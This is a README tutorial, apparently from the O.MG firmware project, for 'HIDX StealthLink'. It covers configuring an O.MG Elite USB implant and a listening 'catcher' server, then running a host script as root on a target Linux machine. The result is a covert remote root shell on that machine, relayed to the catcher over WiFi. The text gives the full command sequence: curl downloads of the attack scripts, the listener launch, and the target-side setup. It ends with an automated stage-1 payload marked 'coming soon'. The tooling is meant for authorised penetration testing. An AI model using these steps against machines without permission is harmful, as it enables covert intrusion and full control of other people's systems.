# HIDX StealthLink - Linux Python Interactive Shell

- [HIDX StealthLink - Linux Python Interactive Shell](#hidx-stealthlink---linnux-python-interactive-shell)
  - [1. Getting Started](#1-getting-started)
  - [2. Configure Catcher Server](#2-configure-catcher-server)
  - [3. Configure O.MG Device](#3-configure-omg-device)
  - [4. Testing on Target Host](#4-testing-on-target-host)
  - [5. Connecting to the shell](#5-connecting-to-the-shell)

## 1. Getting Started
What you will need:
- A Linux "Catcher" server running `Python3`.
- A Linux "Target" host.
- A O.MG Elite Device running the the latest v3 Firmware.
- A Wireless Network accessible to both the O.MG Device and Linux "Catcher" server.

![image](https://github.com/O-MG/O.MG-Firmware/assets/68128502/9a8e1360-07b7-4320-ac05-a4054022877f)

## 2. Configure Catcher Server
- Please ensure that you have a Linux server with Python3 installed, and connected to your network.
  This will serve as our "Catcher" server.
  You will need to have a minimal understanding of Linux and the Terminal.
- Please note the IP Address of your Linux server, as you will need this later in [Step 3]((#3-configure-omg-device)).
  You can get this via the command: 
  `ip addr list`
- Verify that your Linux server has Python3 installed, via the command: 
  `python3 --version`
- If your Linux server does not yet have Python3 installed, you may be able to install it via the command: 
  `sudo apt install -y python3 python3-pip`
  (Note: If this does not work, please review how to install software on your choice of Linux distribution.)
- Download the following script to your server, via the command: 
  `curl -O https://raw.githubusercontent.com/O-MG/O.MG-Firmware/beta/tools/HIDX/python/stealthlink-client-universal.py`
- You may now start the server, via the command: 
  `python3 ./stealthlink-client-universal.py 0.0.0.0 1234`
- You should now see the following message to show the server has started: 
  `Server Listening on 0.0.0.0:1234`
- Later in Step 3, after the O.MG Device connects to your "Catcher" server, you should see a similar message to the following:     
  `Client connected from: 192.168.1.151:9134`

## 3. Configure O.MG Device
Please ensure that you have an O.MG Elite Device running the the latest v3 Firmware. If you are not sure, please update your O.MG Device via the [WebFlasher](https://o-mg.github.io/WebFlasher/).

Connect to the WebUI of the O.MG Elite device, and click on the About button in the header bar of the page and ensure you see "Elite" in the about page.

### Configure HIDX 

First, you should configure your `HIDX Settings`.

Within the O.MG WebUI Header Bar, click on the Settings button, and then the USB button beneath.

Within the section: `HIDX Settings`:
- Enter the Linux "Catcher" server IP Address obtained in `Step 2`
- Enter the Server Port Number: `1234`
- Click on the `HIDX AutoStart on Boot` button
- Click `Change Settings`

<img width="269" alt="omg-webui-settings-usb" src="https://github.com/O-MG/O.MG-Firmware/assets/68128502/8031c583-02f2-4680-b4b0-1f6614949156">

### Configure WiFi

You should configure your O.MG Device to connect via Station Mode to your Wireless Network.
- Within the Settings Menu, click on the NET button.
- Change the WiFi Mode to Station.
- Enter your Wireless Network's SSID and Password.
- Click "Change Settings"

<img width="269" alt="omg-webui-settings-net" src="https://github.com/O-MG/O.MG-Firmware/assets/68128502/30444d30-d21c-4efb-b1ef-862f06a3331b">

Your O.MG Device will now reboot, and will attempt to join your Wireless Network. At this point, on the Linux "Catcher" server, you should see a message in your Terminal similar to this:
`Client connected from: 192.168.1.151:9134`


## 4. Testing on Target Host
For this step, we will manually setup the Target Host to get a feel for how everything should work. Later, we will automate this process with a payload. 

For this tutorial we'll be using Ubuntu 22.04

- Open Terminal as root
- We will need to download the script from [https://github.com/O-MG/O.MG-Firmware/blob/beta/tools/HIDX/python/stealthlink-host-universal.py](https://github.com/O-MG/O.MG-Firmware/blob/beta/tools/HIDX/python/stealthlink-host-universal.py)
  You will need to locate the download file and place it in directory (from this example `/root/payload`, not covered here)
- Install python3 by running
  ```python
  apt update
  apt install python3 python3-pip python3-venv
  ```
- Create the directory `~/payload` and enter the directory:
  ```bash
  mkdir ~/payload
  cd ~/payload/  
- Create a Virtual Environment
  ```bash
  python3 -m venv ~/payload/.venv
  source ~/payload/.venv/bin/activate
  pip3 install libusb_package pyusb
  ```
- Finally to run the python tool (remember we must be root to launch this!)
  ```bash
  python3 stealthlink-host-universal.py
  ```
  You should see the following within your Terminal window:
  ```
  <DEVICE ID d3c0:d34d on Bus 020 Address 011>
  Found and Connecting to Device: VendorID=0xd3c0 (54208), ProductID=0xd34d (54093). [R:8/S:8]
  ```

Now, your Linux device has initiated a Remote Shell via the O.MG Device over USB, and can be accessed by returning to the Linux "Catcher" server.


## 5. Connecting to the Shell
Go back to the Linux "Catcher" server, and the Python3 terminal window.

You should now see the following:
```
!!!! Client connected from 192.168.1.151:9134
HIDX Shell (type '%quit' to exit)
$
```

You can now enter a command within this Terminal window, and it will execute on the Linux host.

```
$ whoami
root
```

## 6. Automating with a Stage 1 Payload
<Coming soon>
